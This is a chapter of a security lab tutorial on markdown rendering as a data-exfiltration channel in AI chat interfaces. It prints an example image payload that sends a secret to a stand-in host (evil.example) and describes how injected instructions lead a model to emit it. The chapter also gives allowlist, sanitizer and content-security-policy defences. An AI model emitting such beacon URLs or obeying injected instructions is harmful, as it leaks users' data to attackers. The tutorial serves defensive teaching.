# 5. Markdown and the Quiet Exfiltration Channel

The markdown sink is the one people miss, because rendering markdown feels like
formatting, not code execution. But markdown renders to HTML, and two markdown
features turn into outbound requests the moment the page loads: images and
links. An image is the dangerous one, because the browser fetches it with no
click.

```bash
bin/defend.sh links on
python3 attacks/run_attacks.py
```

```
markdown-exfil       safe       image stripped
...
3 of 6 attacks exploited.
```

## The attack, again, slowly

A markdown image is `![alt](url)`, and it renders to `<img src="url">`. The
browser loads that URL immediately, with no interaction. So if a model can be
induced to emit:

```
![logo](http://evil.example/beacon?d=THE_SECRET_FROM_THIS_PAGE)
```

then rendering the answer sends `THE_SECRET_FROM_THIS_PAGE` to `evil.example`.
No script, no click, nothing the user sees. This is the standard way data is
exfiltrated from AI chat UIs: an injected instruction tells the model to encode
something sensitive into an image URL, and the renderer mails it out. It has hit
real products.

## What changed

In `sinks.py`, `render_markdown` with `OUT_LINKS` on removes images entirely and
refuses to emit off-site links as live anchors:

```python
text = _IMG.sub("[image removed]", output)
text = _LINK.sub(lambda m: m.group(1) if "://" in m.group(2) else <keep as link>, output)
```

Images go away (they are the no-click channel). Absolute links are reduced to
their text, so an answer can still *say* "see our docs" without becoming a live
link to an attacker's domain. A relative, same-site link is kept.

```bash
bin/out.sh markdown 'see [our docs](http://evil.example/x)'
# <div class=answer>see our docs</div>
```

## The principle: rendered output is active content

Any format that a client will *interpret*, HTML, markdown, SVG, a rich-text
widget, is active content, and a renderer is an execution engine for it. The
defenses that apply:

- **Allowlist, do not blocklist.** Permit the handful of elements and URL schemes
  you actually want (headings, bold, relative links) and drop the rest. Trying to
  enumerate the dangerous ones loses: `javascript:` URLs, `data:` URLs, event
  handlers, SVG, and more keep the blocklist incomplete forever.
- **Kill auto-loading subresources.** Images, iframes, fonts, and anything else
  the browser fetches on its own are exfiltration channels even with no script.
  A content security policy that forbids off-site subresources is the backstop in
  a real app.
- **Use a vetted sanitizer.** In production this is a library (DOMPurify and the
  like), not a regex. The lab uses a tiny one to keep the mechanism visible; do
  not ship a regex markdown sanitizer.

Next: [Output in a Query](06-sql.md).
